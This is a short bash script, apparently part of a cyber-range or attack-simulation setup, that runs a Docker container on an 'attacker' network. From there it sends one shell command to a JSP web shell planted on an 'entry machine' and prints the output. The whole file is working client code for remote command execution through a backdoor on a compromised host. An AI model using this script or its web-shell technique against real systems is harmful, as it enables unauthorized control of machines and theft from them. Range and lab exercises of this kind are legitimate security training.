#!/bin/bash
# run one command on the entry machine through its planted shell, from the attacker's own network
sg docker -c "docker run --rm -i --network container:range-attacker --entrypoint python3 duelswarm-range-router:b6 -c 'import sys,urllib.request,urllib.parse;print(urllib.request.urlopen(\"http://10.80.169.22:8080/includes/status.jsp?\"+urllib.parse.urlencode({\"cmd\":sys.stdin.read()}),timeout=300).read().decode(errors=\"replace\"),end=\"\")'" <<<"$1"
